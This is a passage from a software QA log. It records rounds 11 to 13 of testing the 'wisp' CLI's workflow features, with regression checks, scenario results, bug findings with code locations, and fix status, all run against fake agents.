   - Expected: run rows carry `workflow: <name>` (or `kind: run`), and `rerun <step task>` says `it is a step of run
     <id>: rerun <id> runs the workflow, workflows edit <id> --retry judge the step`. (R7 #8 asked for a runs-only list;
     this is the JSON and rerun side.) Code: the `ls` JSON rows in `crates/wisp/src/tasks_cli.rs`; the rerun path
     (`rerun_workflow`, `tasks_cli.rs:610`).
5. **UX gap, low–med**: nothing in the CLI shows what a workflow takes.
   - `x workflows list` prints a `name` column only; `workflows show rel` → `has no show`; `run rel --help` prints the
     generic `run` help; `run rel` names one missing input at a time (`rel needs channel=…`). The `description:` and
     `inputs` are only in `workflows list --json` / `export workflow.rel`.
   - Expected: `workflows list` with description and inputs (`rel  Cut a release  version= notes=none channel=`), and
     `wisp run <workflow> --help` listing its inputs with their defaults. Code: `workflows.list` text rendering
     (`plugins/workflows/host/src/lib.rs`), `run_named`.
6. **UX gap, low**: wording.
   - `rerun <run> --wait` → `◌ workflow the workflow again: <id>`: `follow_run` gets the formula label as the name
     (`tasks_cli.rs`, `follow_run(…, name, …)`); expected `◌ workflow en (again): <id>`.
   - A wrong output says `lacks`: `"APPROVE"` (a text) → `its output lacks verdict`; `verdict: approve` → `lacks verdict
     as one of APPROVE, REJECT`. Expected `its output was a text, not an object` / `verdict was "approve", not one of
     APPROVE, REJECT`.
   - `workflows status <run>` text: `done 2` beside `state failed` (it counts ended steps), and a failed step's why isn't
     in the table.

## Round 11 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 4a00d7a1, copied to `/tmp/wf11/bin/wisp`, port 4969, `HOME=/tmp/wf11/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; the server's fake agent reads
`FAKE_CREW_BLOCK_FILE=/tmp/wf11/block.json` (switched per scenario), `FAKE_GATE=/tmp/wf11/gate` and `FAKE_SAY`. Repo
`/tmp/wf11/repo` (origin the local bare `/tmp/wf11/remote.git`) with round 10's `.wisp/` files; new formulas in
`/tmp/wf11/f11/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf11/mcp.py`); the lead agent's calls go to `/api/mcp` with a
gated task's headers (`/tmp/wf11/hmcp.py`). `x` is `/tmp/wf11/x` (the wrapper plus `[exit=N]`).

### Regression check

| Earlier finding | Now |
|---|---|
| R10 #1 `validate`/`plan`/`apply --formula F` | holds: `validate --formula ../f/s8b.yml` → the file's 2 errors, exit 1; `plan`/`apply --formula` the same; `validate ../f/s8b.yml` → `for a file, wisp validate -f …`, exit 2. Nit: the plan header reads `Plan (/private/tmp/wf11/repo/../f/s8b.yml)` (path not normalised) |
| R10 #2 `run <wf> --agent/--model`, `-d` | holds: `--agent`/`--model` refused with why, exit 2; `run tiny -d who=bob` starts the run |
| R10 #3 `wisp wait <agent run>` | holds once the run has an owner (steps, `done`, `--json` the run's view). **FAIL** in its first moments: `no task <run>`, exit 4 (finding 1) |
| R10 #6 wording | holds: `◌ workflow tiny: <id>` on rerun; `needs verdict as one of APPROVE, REJECT (it gave {"verdict":"approve"})`, `needs verdict (it gave "APPROVE")` |
| R9 #1 / R10 `--factory F --wait` on launch | holds: `wisp "add a div function" --factory gfac --wait --timeout 8` → `▦ gfac: ✓ build · ● review`, exit 124. **FAIL** on two other paths: `wisp run "<prompt>" … --wait` (finding 2) and `rerun <factory task> --wait` (finding 3) |
| R9 #4 `rerun <run> --wait` | holds for a run a second old. **FAIL** right after `run --json`: the run's task reran as a prompt (finding 1) |
| R3 #5 `reply <run task>` refused | holds a second after the run starts. **FAIL** right after: `✓ sent`, an agent runs on the run's task (finding 1) |
| R1 #4 status right after run, R3 #2/#3 stop and `--timeout` (124), R3 #11 / R5 #11 not-found wording and exit 4, R4 #3 `[n]`, R5 #1 `run <wf> --formula`, R6 #4 foreach cap said once, R7 #1 required outputs, R8 #1 `if:` per item, R9 #1 `enum`, R9 #2 `wait <run>` steps | hold |
| R8 #6 retry says why, R6 #1 stopped factory exit | not re-run this round |

Still open and seen again (not re-reported): R1 #7 / R4 #10 (an agent name is checked at `validate` but not at
`workflows_run` with a `spec` or `run --formula`: `agent: Claude` starts and fails; `needs: "a"` over MCP → `invalid type:
string "a", expected a sequence`, no field named), R3 #7 (`show <run>` has no steps), R4 #7 (a `worktree: true` step's
work: `check` ran in `/tmp/wf11/repo`, `fix` in `~/.wisp/worktrees/repo-…`), R6 #4b (a list input given as a text; the
same over MCP: `"files": "[\"a.js\",\"b.js\"]"` → `foreach … gave a text, not a list`), R7 #5 (`--change` + `--retry` a
failed step), R7 #11 (`depends_on` said twice), R8 #4, R9 #6, R10 #4, #5.

### Scenarios

| # | Scenario (persona: goal → steps → expected) | Result |
|---|---|---|
| 1 | Newcomer writes `triage` with slips (`agent: Claude`, `${{ input.issue }}`, `needs: fix`, `depends_on`, `promt`, `outputs.text`, `needs: [reviw]`, step `ship-it`) → `validate -f`, fix, `validate -f` → each slip named with the fix | PASS for the errors and fields. GAP: no "did you mean" for `promt`, `reviw`, `input.` (agent names get one); a lone `needs: fix` is refused, not read as `[fix]` (finding 10) |
| 2 | Inputs on the command line: `who=`, `--who=bob`, `--input who=bob`, `who=bob who=amy`, `WHO=bob`, `"who = bob"`, `who='"a b"'` → last value wins, slips refused as usage errors | PASS for values (last wins, empty kept). Nit: `tiny has no input WHO` exits 1, the other slips exit 2 (finding 10) |
| 3 | Fix and retry: `en` answers `verdict: MAYBE` → `run en --wait --json`, fix the answer, `workflows edit <run> --retry judge`, `wait <run>` | PASS: `✓ judge`, `✓ ship`, done. Nit: `edit` prints `ok true` and `workflows_status says where…` (an MCP name) (finding 9) |
| 4 | Rename a workflow in `.wisp/` (`fresh` → `fresh2`) → `plan`, `apply`, `workflows list` → old one named with `--prune` | PASS |
| 5 | Factory from a script: `wisp run "add a mul function" --factory gfac --wait --timeout 8`, then `rerun <it> --wait --timeout 8` with the review gated → exit 124 both | **FAIL**: both exit 0 at once (findings 2, 3) |
| 6 | User's harness over `wisp mcp`: `workflows_list`, `workflows_run files` with a text and a JSON-text list, `workflows_status` | PASS for list/status; the JSON-text list fails at run (R6 #4b, open) |
| 7 | Lead agent: `workflows_run` specs with slips (`needs: "a"`, `promt`, `outputs.n` + bad schema + `needs: [zz]`, `agent: Claude`), `name: nosuch`, `wait: true`, status without id; then the user `wisp wait`s the agent's run at once | PASS for the schema/expression refusals (all four in one message). **FAIL**: `wisp wait <run>` right after → `no task`, exit 4 (finding 1); `agent: Claude` starts and fails (R1 #7, open) |
| 8 | Stop a run from the CLI: `wisp stop <run>`, then `workflows status`, `wait` | PASS: `stopped`, `– b the run was stopped`, exit 1 |
| 9 | Monorepo user runs from `src/deep`: `run tiny --wait`, `validate`, `plan`, `apply --yes`; then from a folder with no `.wisp/` | `run` PASS. **GAP**: `validate`/`plan`/`apply` print two usage lines, exit 2, no reason and no look up the tree (finding 7) |
| 10 | Release flags: `ty` (`dry: false`, `n: 3`; `if:` on `inputs.dry == false`, `inputs.n > 5`, `!inputs.dry`) with defaults, `dry=true`, `dry=false n=10`, `n=9`; `== true` with `dry=true` | **FAIL**: `dry=false` skips `apply` (`inputs.dry == false` was false) while `!inputs.dry` runs; `dry=true` skips an `== true` step (finding 5). Numbers PASS |
| 11 | Optional lint: `opt` (`lint` optional with an output schema it misses, `report` reads `tasks.lint.state`) | PASS: `✗ lint …`, `report` got `lint=failed ok=`, run `done`, exit 0 |
| 12 | Agent picked by an input: `pick agent=codex`, `agent=gpt5`, `agent=Codex` | PASS for codex. **GAP**: the other two `✗ a it ended error`; the reason (`no harness gpt5`) is only on the step's task (finding 8) |
| 13 | CI timeouts: `run long --wait --timeout 3s`, `1m30s`, `abc`; `wait <run> --timeout 3 [--json]` on a running run | `3s` PASS (124). **FAIL**: `abc`/`1m30s` start the run, then exit 2 (finding 4); `wait --timeout` shows no steps and `--json` the held task (finding 6) |
| 14 | Discoverability: `workflows --help`, `workflows run tiny who=x`, `workflows run tiny --wait`, `workflows run --name tiny --inputs '{…}'` | **GAP**: the first two refused without pointing at `wisp run tiny who=x` (finding 9) |
| 15 | Change an output schema (`enum` + `NEEDS_WORK`) → `plan` (nested diff), `apply`, `export workflow.en`, `validate -f`/`plan -f` the export | PASS |

### Status (fix/wf-r12)

| Finding | Status |
|---|---|
| 1 `reply`/`rerun`/`wait` in a run's first moments | fixed: its first view is written before `workflows.run` answers; a starting run's status names its owner |
| 2 `wisp run "<prompt>" --wait` doesn't wait | fixed: waits (a factory to its end) and exits as a launch does |
| 3 `rerun <factory task> --wait` returns after a station | fixed |
| 4 `--timeout abc` checked after the run started | fixed: said before |
| 5 `dry=false` from `k=v` is text | fixed: true/false are booleans |
| 7 `validate`/`plan`/`apply` from a repo subfolder | fixed: the repo's `.wisp/` (never past the repo's top) |
| 8 a step that never started says only "it ended error" | fixed: its turn's error is said |
| 6, 9, 10 | open |

### Findings (round 11)

1. **bug, high**: a run's first moments: `rerun`, `reply` and `wait` on it act on a half-made run.
   - `R=$(w run tiny --json | jq -r .id); x rerun $R --wait` → `◌ R → <new>  (as it ran)`, `Reruns … review`, exit 0: a
     lone claude ran the prompt `Run the workflow tiny: a, b` (seen in `rec/claude.jsonl`); `workflows status <new>` →
     `no workflow run`. The same a second later → `◌ workflow tiny: <id>`, steps, done.
   - `R=$(w run long --json …); x reply $R "hi"` → `✓ sent`, exit 0; claude ran on the run's task (`Run the workflow long:
     a, b`), and `wait $R` then shows that agent's answer (`All done. ✓ Fake claude finished`). A second later the same
     reply is refused (`This task is a workflow run's: …`).
   - A lead agent's `workflows_run long`, then at once `w workflows status $R --json` → `state starting, owner null`;
     `x wait $R --timeout 2 --json` → `✗ no task <id>`, exit 4 (2 of 2). A few seconds later it waits (exit 124).
   - Expected: the run's task is marked as the run's from the moment it exists (the `held` run view written with the task,
     not after), and `wait <run>` on a `starting` run waits. Code: `plugins/workflows/host/src/run.rs:850` creates the
     task with `ext {workflow, state: "starting"}` and no `runs` entry; the follow-up veto (`lib.rs:396`) and
     `rerun_workflow` (`crates/wisp/src/tasks_cli.rs:618`) look for `runs[].held`; `wait_run_or`
     (`crates/wisp/src/scripted.rs:193`) needs `owner`.
2. **bug, high**: `wisp run "<prompt>" --wait` ignores `--wait` and `--timeout`.
   - `x run "add a pow function" --wait --timeout 8` → `◌ launched: run add a pow function (…)`, exit 0 at once; the same
     with `--factory gfac` (review gated) → exit 0, while `wisp "add a div function" --factory gfac --wait --timeout 8`
     waits and exits 124. `run "gate gf1 hello" --wait --timeout 5` → exit 0. (`--factory` is honoured: `▦ gfac`.)
   - Expected: a prompt reached through `run` waits like any launch (or `run` refuses `--wait` and says `wisp "…" --wait`);
     a CI line `wisp run "fix the tests" --wait` now passes whatever the agent does. Code: `recipe_run`
     (`crates/wisp/src/commands.rs:352`) creates the task and returns; it never reads `--wait`/`--timeout`.
3. **bug, med**: `wisp rerun <factory task> --wait` returns when the first station ends.
   - Review gated: `x rerun 01a231f53905… --wait --timeout 8` → `Reruns … review <new>`, exit 0 at once; `wait <new>
     --timeout 5` → `▦ gfac: ✓ build · ● review`, exit 124. (R8 #9 / R9 #1 on the rerun path.)
   - Expected: as the launch's `--wait`: a factory still running isn't settled; exit 124 at the limit. Code: the `--wait`
     loop in `rerun` (`crates/wisp/src/tasks_cli.rs:584`) uses `scripted::wait` + `wait_exit(&seen, None, late)`.
4. **bug, med**: `wisp run <workflow> --wait --timeout <bad>` starts the run, then refuses the flag.
   - `x run tiny --wait --timeout abc` → `◌ workflow tiny: 01a231f87d45…` then `✗ --timeout abc: seconds, or 30s, 10m,
     2h`, exit 2; the run goes on (paid steps). `wisp "hello" --wait --timeout abc` and `rerun … --timeout abc` refuse
     before anything starts. (`1m30s` is refused too; fine if it stays so.)
   - Expected: checked before `workflows.run`. Code: `follow_run` (`tasks_cli.rs`, `wait_limit` after the run started);
     `run_named` should call `wait_limit` first (and `run_overlay`, which shares `follow_run`).
5. **bug, med**: a bool input given on the command line compares unequal to `false`/`true`.
   - `ty` (`inputs: { dry: false }`): `run ty dry=false --wait` → `– apply if: ${{ inputs.dry == false }} was false` but
     `✓ notdry` (`!inputs.dry`) ran; with `== true`, `dry=true` → `– apply … was false`. The default (a real `false`) and
     numbers (`n=10` → `inputs.n > 5` true) work. Over MCP a JSON bool works.
   - Expected: an input whose default is a bool/number is read as one from `k=v` (as `n=10` already compares), or `==`
     reads `"false"` as `!` does. Code: `run_named` (`tasks_cli.rs:654`, only `[`/`{` are JSON) and `==` in the
     expression evaluator (`plugins/workflows/core/src/lib.rs`).
6. **UX gap, med**: waiting with a limit on a running run shows nothing of it.
   - `run long --wait --timeout 3` → `still running after 3s: wisp wait <id>` (no step lines); `wait <user run> --timeout 3`
     → the held task's header only (`◌ long (workflow) [running, still running]`), `--json` the task (`agent`, `cwd`, …)
     not the run's view; `wait <agent run> --timeout 3 --json` → the text line, not JSON. A factory's timeout prints `▦
     gfac: ✓ build · ● review`.
   - Expected: the steps so far (`✓ a`, `● b`) and, with `--json`, the run's view with `timedOut: true`. Code:
     `follow_run` (`tasks_cli.rs:785`), `wait_run` (`scripted.rs:211`), and the plain-task path `wait <run task>`
     (`commands.rs:60`).
7. **UX gap, med**: `validate`, `plan` and `apply` don't find `.wisp/` from a subfolder, and say nothing when there is none.
   - In `/tmp/wf11/repo/src/deep`: `run tiny --wait` works, but `validate` → `wisp diff|validate -f F …` / `a task that
     starts with validate: wisp -- validate …`, exit 2; `plan` and `apply --yes` the same. In a folder with no `.wisp/`:
     the same two lines.
   - Expected: look up to the git root for `.wisp/` (and say which one), or `✗ no .wisp/ here (the repo's is ../../.wisp:
     run from /tmp/wf11/repo, or -f ../../.wisp)`. Code: `folder()` (`crates/wisp/src/folder.rs:30`) checks only `cwd`.
8. **UX gap, med**: a step that never started says only `it ended error`.
   - `run pick agent=gpt5 --wait` (and `agent=Codex`, `run cap --formula …` with `agent: Claude`) → `✗ a  it ended error`;
     `workflows status --json` `why: "it ended error"`; only `show <step task>` says `✗ Not started  no harness gpt5`.
   - Expected: the step's why carries the task's reason (`no agent gpt5: claude, codex, …`); an agent that comes from an
     input can be checked when the run starts, since the inputs are known. Code: `outcome`
     (`plugins/workflows/host/src/run.rs:468`).
9. **UX gap, low**: `wisp workflows run|edit` from the CLI.
   - `workflows run tiny who=x` → `wisp workflows run doesn't take "tiny" here (see --help)`; `workflows run tiny --wait`
     → `has no --wait: --name --spec …`. Neither points at `wisp run tiny who=x --wait`, the form that does both.
   - `workflows edit <run> --retry judge` prints `ok true` and `said Done: retrying judge. workflows_status says where the
     run is.` (an MCP tool name; R7 #14 fixed the same for `stop`). Expected: `✓ retrying judge: wisp wait <run>`.
10. **UX gap, low**: YAML and input slips.
    - `promt` → `unknown field (fields: …)`, `needs: [reviw]` → `no task named reviw`, `${{ input.issue }}` → `reads
      nothing (tasks., inputs., …)`: no "did you mean prompt / review / inputs.issue" (an agent name gets one).
    - `needs: fix` → `should be array, not "fix"`: one name could read as `[fix]` (an agent writes it too, R4 #10).
    - `run tiny WHO=bob` → `tiny has no input WHO: it takes who=…`, exit 1; the other `run <wf>` slips exit 2.

## Round 12 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 0735ad47, copied to `/tmp/wf12/bin/wisp`, port 4968, `HOME=/tmp/wf12/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE` gives every
answer `{"type":"output","value":{"verdict":"APPROVE","score":7}}`; `FAKE_GATE=/tmp/wf12/gate`. Repo `/tmp/wf12/repo`
(round 11's `.wisp/`, applied), formulas in `/tmp/wf12/f12/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf12/mcp.py`); the
lead agent's calls go to `/api/mcp` with a gated task's headers (`/tmp/wf12/hmcp.py`). `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R11 #1 a run's first moments | holds: `run long --json` then at once `reply $R hi` → `This task is a workflow run's: …`, exit 1; `wait $R --timeout 2` → 124; `rerun $R --wait --timeout 2` → `◌ workflow long: <new>`, 124 |
| R11 #2 `wisp run "<prompt>" --wait` | holds: waits; `--factory gfac` (review gated) → `▦ gfac: ✓ build · ● review`, exit 124 |
| R11 #3 `rerun <factory task> --wait` | holds: exit 124 at the limit |
| R11 #4 `--timeout abc` | holds: `✗ --timeout abc: …`, exit 2, no run started |
| R11 #5 bool inputs from `k=v` | holds: `dry=false` → `✓ apply`, `✓ notdry`; `dry=true n=10` → `– apply`, `✓ big`, `– notdry` |
| R11 #7 `.wisp/` from a subfolder | holds in `src/deep` (`validate`, `plan`). Outside any repo with no `.wisp/`: still the two usage lines, exit 2, no "no .wisp/ here" (the second half of #7) |
| R11 #8 a step that never started | **FAIL**: `run pick agent=gpt5 --wait` (and `agent=Codex`) → `✗ a  it ended error`; `--json` `why: "it ended error"`; the reason is only in the step's `said` (`status: blocked · summary: no harness gpt5 · title: Not started`) (finding 1) |

Still open and seen again (not re-reported): R6 #4b (`files=a.js`, `files=a.js,b.js`, `files=[a.js, b.js]` → `gave a text,
not a list` after the run started), R7 #11 (an unknown field said twice: `steps:` under a workflow → `unknown field
(fields: …)` and `unknown field \`steps\`, expected one of …`), R11 #6 (`wait <run> --timeout` shows the header only), R11 #9
(`workflows edit … --skip a` → `ok true` / `workflows_status says where the run is.`), R11 nit (plan header
`Plan (/private/tmp/wf12/repo/src/deep/../../../f12/ty.yml)`).

### Scenarios

| # | Scenario (persona: goal → steps → expected) | Result |
|---|---|---|
| 1 | Edit-run loop: change `tiny`'s prompt in `.wisp/wisp.yml`, forget `apply`, `run tiny --wait` → runs the file, or says it differs | **GAP**: the applied (old) prompt ran, nothing said; `plan` shows `1 to change` (finding 2) |
| 2 | Rerun after a change: apply the edit, `rerun <old run> --wait`, `--from latest`, `--formula .wisp/wisp.yml`, `rerun <run> who=bob` | **FAIL**: all three reruns ran the old prompt (`TINYNEW`), the flags silently ignored; `who=bob` → bare usage, exit 2 (finding 3) |
| 3 | Read outputs: `run en --wait --json`, `workflows status <run>`, `wait <run>`, `show <judge step task>` | `--json` PASS (`out: {verdict, score, text}`). **FAIL**: `show <step>` prints `▪ output (output: update wisp to see this)`; text `status`/`wait` show no output (finding 4) |
| 4 | YAML slips: cycle, self-need, undeclared input, reads a step it doesn't need, empty tasks, `wisp: 2`, tabs, duplicate key, `workflow:` (singular), `steps:` | PASS for each (named, with the fix). Nits: the duplicate key leaks `set DuplicateKeyPolicy in Options if acceptable`; `steps:` said twice (R7 #11) |
| 5 | Unclosed expressions: `prompt: "… ${{ inputs.x "`, `if: "${{ inputs.x == y"` | **FAIL**: the prompt passes `validate`, then `✗ a  a ${{ without its }}` at run; `if:` says `'$' isn't part of an expression` (finding 5) |
| 6 | Output schema slips: `required: [verdikt]`, `type: int`, `${{ tasks.a.output.verdit }}`, shorthand `output: { verdict: string, score: number }`, `output: string` | PASS for the first three (`its schema says verdict`). **FAIL**: both shorthands pass `validate` and run unchecked (finding 6) |
| 7 | User's harness over `wisp mcp`: `workflows_run tiny`, `wisp_wait <run>`, `workflows_status`, a failed run, a stopped run, `wisp_get` | `workflows_run`/`status` PASS. **GAP**: `wisp_wait`/`wisp_get` on a run → `tiny (workflow) [review] <id>` / `[error]`, no steps, outputs or why; `timeout: 3` (not `timeout_seconds`) silently waits the 240 s default (finding 7) |
| 8 | Lead agent: three `workflows_run` at once (`tiny`, an inline `spec` with an output, `files` with a JSON list), then the user `wisp wait`s each | PASS: all three `done`, the spec's `s` got `APPROVE`. Nit: the spec run is `Started the workflow workflow` |
| 9 | Change my mind at once: `run long --json` then at once `stop`, `wait`; `workflows edit --skip a` then `workflows stop`; `edit --retry a` on a fresh `tiny` | **FAIL**: `wait` right after `stop` → `– a`, `– b`, `running`, exit 1 (3 of 3); a second later the run is `stopped` (finding 8). The rest PASS |
| 10 | Nightly workflow: `on: { schedule: "0 9 * * *" }`, `on: { push: … }`, `on: "every 5 minutes"` → `validate`, `plan` | **GAP**: all accepted (`✓ 3 resources`, `3 to add`), nothing runs and nothing says so (finding 9) |
| 11 | Monorepo paths: from `src/deep`, `validate -f ../../.wisp/wisp.yml`, `plan --formula ../../../f12/ty.yml`, `run ty --formula … --wait`, `apply -f` a broken file, a missing file | PASS (broken file: `3 problems: nothing can be applied`, exit 1; missing: `No file at …`, exit 1) |
| 12 | CI exit codes: `run pick agent=gpt5 --wait --json` (1), `run long --wait --timeout 2 --json` (124, `timedOut: true`), `stop` several runs in one line, `ls --workflow long --state running` | PASS |

### Status (fix/wf-r13)

| Finding | Status |
|---|---|
| 1 a step that never started says only "it ended error" | fixed: the failed turn's text is said, flagged as an error or not |
| 3 `rerun <run> --from/--formula` dropped | fixed: refused with how to run the workflow as it is now |
| 5 an unclosed `${{` passes validate | fixed |
| 6 `output:` shorthand passes validate | fixed: refused, with a JSON Schema example |
| 7 MCP `wisp_wait`/`wisp_get` on a run say only its state; `timeout` ignored | fixed: the run and its steps; `timeout` read as `timeout_seconds` |
| 8 `stop` then `wait` prints a stale `running` view | fixed: waits for the run's last view |
| 9 workflow-level `on:` passes and never starts | fixed: validate says so and shows the trigger that does |
| 10 `wisp run "<prompt>"` sent "run <prompt>" | fixed (one quoted argument is the prompt) |
| 2, 4, rest of 10 | open |

### Findings (round 12)

1. **bug (regression of R11 #8), med**: a step that never started still says only `it ended error`.
   - `x run pick agent=gpt5 --wait` → `✗ a  it ended error`; `workflows status <run> --json` → `why: "it ended error"`,
     `said: "status: blocked · summary: no harness gpt5 · title: Not started"`. Same for `agent=Codex`.
   - Expected: `✗ a  no harness gpt5 (claude, codex, …)`. Code: `outcome` (`plugins/workflows/host/src/run.rs:466`) reads
     the last turn's text only when there is an error turn; a task that never started has no turn (`last` is None), so
     the reason on its presentation (`Not started / no harness gpt5`) is never read.
2. **UX gap, med**: `wisp run <wf>` runs the applied workflow while `.wisp/` says something else, and says nothing.
   - Edit `tiny.a.prompt` in `.wisp/wisp.yml` (`TINYNEW` → `TINYEDITED`), no apply: `x run tiny --wait` → `done`; the agent
     got `TINYNEW hi world`; `plan` → `1 to change`. The edit-run loop a user lives in silently runs yesterday's file.
   - Expected: run the file's version, or at least `! .wisp/wisp.yml changes tiny since it was applied (wisp apply);
     ran the applied one`. Code: `run_named` (`crates/wisp/src/tasks_cli.rs:658`) never compares with `folder()`.
3. **bug, med**: `wisp rerun <run>` can only rerun the old spec with the old inputs, and drops the flags that say otherwise.
   - After applying `TINYEDITED`: `rerun 01a2320027b5… --wait`, `--from latest --wait` and `--formula .wisp/wisp.yml --wait`
     each → `◌ workflow tiny: <new>`, `done`; every one sent `TINYNEW hi world`. `rerun <run> who=bob` → the rerun usage
     lines (`… a task that starts with rerun: wisp --wait -- rerun …`), exit 2, no reason.
   - Expected: `--from latest` reruns the workflow as applied now (`--formula F` as in F), `k=v` changes an input; or each is
     refused with why (`a run reruns as it ran: wisp run tiny who=bob`). Code: `rerun_workflow`
     (`tasks_cli.rs:619`) takes `v.now`/`v.spec` and the old inputs, and gets no flags.
4. **bug, med**: a step's output can't be read in the CLI's text views.
   - `x show <en's judge step task>` → `▪ output` / `(output: update wisp to see this)` on the current build;
     `workflows status <run>` (text) lists `id state agent` per step; `wait <run>` prints `✓ judge  All done.`. The
     `verdict: APPROVE` is only in `--json`.
   - Expected: the CLI renders the `output` block (a key/value list) and `status`/`wait` show each step's output fields.
     Code: `plugins/cli/core/src/blocks/mod.rs:142` (no `output` renderer), the status table in the `workflows status`
     text view.
5. **bug, low**: an unclosed `${{` in a prompt passes `validate`, then fails the run.
   - `f12/s9.yml` (`prompt: "UNC ${{ inputs.x "`): `validate -f` → `✓ 1 resource`, exit 0; `run unc --formula … --wait` →
     `✗ a  a ${{ without its }} in "UNC ${{ inputs.x "`, exit 1. In `if: "${{ inputs.x == y"` validate says
     `tasks.b: '$' isn't part of an expression` (no field, no "add }}").
   - Expected: validate says `tasks.a.prompt: ${{ without its }}` (the run already knows how). Code: the expression scan
     in `plugins/workflows/core/src/lib.rs` (`undeclared`/checks), which skips a `${{` with no `}}`.
6. **bug, med**: an `output` that isn't a JSON Schema passes `validate` and is never checked.
   - `f12/o2.yml`: `output: { verdict: string, score: number }` and `output: string` → `✓ 1 resource`; at run the agent is
     told `Schema: {"score":"number","verdict":"string"}` / `Schema: "string"`; `d` (`string`) accepted an object.
   - Expected: refuse (`tasks.c.output: a JSON Schema: { type: object, properties: { verdict: { type: string } } }`) or
     read the shorthand as that schema. Code: `schema_problems` (`plugins/workflows/core/src/lib.rs:155`) only checks a
     schema that has `type`/`properties`.
7. **UX gap, med**: the user's harness can't wait for a workflow run's result.
   - `wisp mcp`: `workflows_run tiny` → `wisp_wait {id: <run>, timeout_seconds: 20}` → `tiny (workflow) [review] <id>`; a
     failed run → `pick (workflow) [error] <id>`; a stopped one → `[error]`; `wisp_get` the same. No steps, outputs or
     why, while `wisp wait <run>` prints them. `wisp_wait {timeout: 3}` (the common name) is ignored and waits 240 s
     (`workflows_run` refuses unknown fields; `wisp_wait` doesn't).
   - Expected: `wisp_wait`/`wisp_get` on a run return the run's view (`✓ a …`, outputs, `done|failed|stopped`, why), as the
     CLI's `wait <run>` does; unknown arguments refused. Code: `crates/wisp/src/mcp_tasks.rs:230` (`scripted::wait` +
     `read`, not `wait_run`).
8. **bug, low**: `wisp wait <run>` right after `wisp stop <run>` in its first moments prints a run still running.
   - `R=$(w run long --json …); w stop $R; x wait $R --timeout 5` → `– a`, `– b`, `running`, exit 1 (3 of 3); `--json` →
     `endedAt: null`. A second later `workflows status` says `stopped` (`a failed stopped`, `b the run was stopped`).
     Stopping 1.5 s in prints `✗ a stopped`, `– b the run was stopped`, `stopped`.
   - Expected: wait for the run's final view (as it does later). Code: `wait_run_or` (`crates/wisp/src/scripted.rs:193`)
     returns when the held task ends and reads the view written by `start` (R11 #1 fix) before `drive` writes the last one.
9. **UX gap, med**: a workflow's `on:` is accepted and does nothing.
   - `f12/t1.yml` (`on: { schedule: "0 9 * * *" }`, `on: { push: { branches: [main] } }`, `on: "every 5 minutes"`) →
     `validate` `✓ 3 resources`, `plan` `3 to add`; no run ever starts and nothing says so. `plugins/workflows/README.md`
     lists `on: { trigger }` under "Not yet"; the `trigger` kind exists.
   - Expected: validate/plan say `on: isn't wired: start it with a trigger (triggers: … workflow: nightly)`, or refuse
     the field until it works. Code: `WorkflowSpec.on` (`plugins/workflows/api/src/lib.rs:120`), never read.
10. **UX gap, low (nits)**:
    - `wisp run "add a pow function"` sends the agent `run add a pow function` (the command word kept; title the same)
      (`recipe_run`, `crates/wisp/src/commands.rs:355`).
    - A lead's inline `spec` run is `Started the workflow workflow (2 steps)`.
    - A duplicate YAML key: `duplicate mapping key: v, set DuplicateKeyPolicy in Options if acceptable` (the library's
      advice).
    - `wisp "…" --factory gfac --wait --json` prints the raw task (factory under `ext.wisp.factory`), not a run view as
      `run <wf> --wait --json` does.

## Round 13 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at ceeff72c, copied to `/tmp/wf13/bin/wisp`, port 4967, `HOME=/tmp/wf13/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE` gives every
answer `{"type":"output","value":{"verdict":"APPROVE","score":7}}`; `FAKE_GATE=/tmp/wf13/gate`. Repo `/tmp/wf13/repo`
(round 12's `.wisp/wisp.yml`, applied), formulas in `/tmp/wf13/f13/*.yml`. The user's MCP is `wisp mcp`
(`/tmp/wf13/mcp.py`); the lead agent's calls go to `/api/mcp` with a gated task's headers (`/tmp/wf13/hmcp.py`). `x` =
the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R12 #1 a step that never started says only "it ended error" | **FAIL** (third time): `run pick --formula f13/pick.yml agent=gpt5 --wait` → `✗ a  it ended error`; `--json` step `why: "it ended error"`, `said: "status: blocked · summary: no harness gpt5 · title: Not started"` (finding 1) |
| R12 #3 `rerun <run> --from/--formula` | holds: both refused, exit 2. Still: `rerun <run> who=bob` → the bare `wisp rerun` usage, exit 2; the refusal says `wisp run <name> [k=v…]`, not `wisp run tiny` (finding 8) |
| R12 #5 unclosed `${{` | holds: `tasks.a.prompt: a ${{ without its }}`, exit 1 (CLI and an agent's inline `spec`) |
| R12 #6 `output:` shorthand | holds: refused with a JSON Schema example (CLI and inline `spec`) |
| R12 #7 MCP `wisp_wait`/`wisp_get` on a run | holds: `workflow tiny: done`, `- a [done] All done.`; `timeout: 20` honoured |
| R12 #8 `stop` then `wait` | holds: 3 of 3 `✗ a stopped`, `– b the run was stopped`, `stopped`, exit 1 |
| R12 #9 workflow-level `on:` | holds: refused with the trigger that starts it (but see finding 2: the hinted trigger runs elsewhere) |
| R12 #10 `wisp run "<prompt>"` | holds: the agent got `add a pow function` |
| Spot checks R3 #3, R5 #11, R8 #7, R11 #1, #2, #4 | hold (`--timeout 2` → 124; `workflows status nosuch` → 4; `ls --state error`; `validate --formula F`; `run tiny --agent codex` refused; `--timeout abc` → 2) |

Still open and seen again (not re-reported): R12 #4 (no output in text views: `ret`'s `--wait` shows no attempts or
fields), R7 #11 (`unknown field` said twice: `factories.f1` `promt`, `f4` `check`).

### Scenarios

| # | Scenario (persona: goal → steps → expected) | Result |
|---|---|---|
| 1 | New workflow: add `newwf` to `.wisp/wisp.yml`, forget `apply`, `run newwf --wait`; typo `run tinyy --wait` → told it's unapplied / "did you mean tiny" | **GAP**: both `no declared task, recipe or workflow named …` + usage, exit 2 (finding 7) |
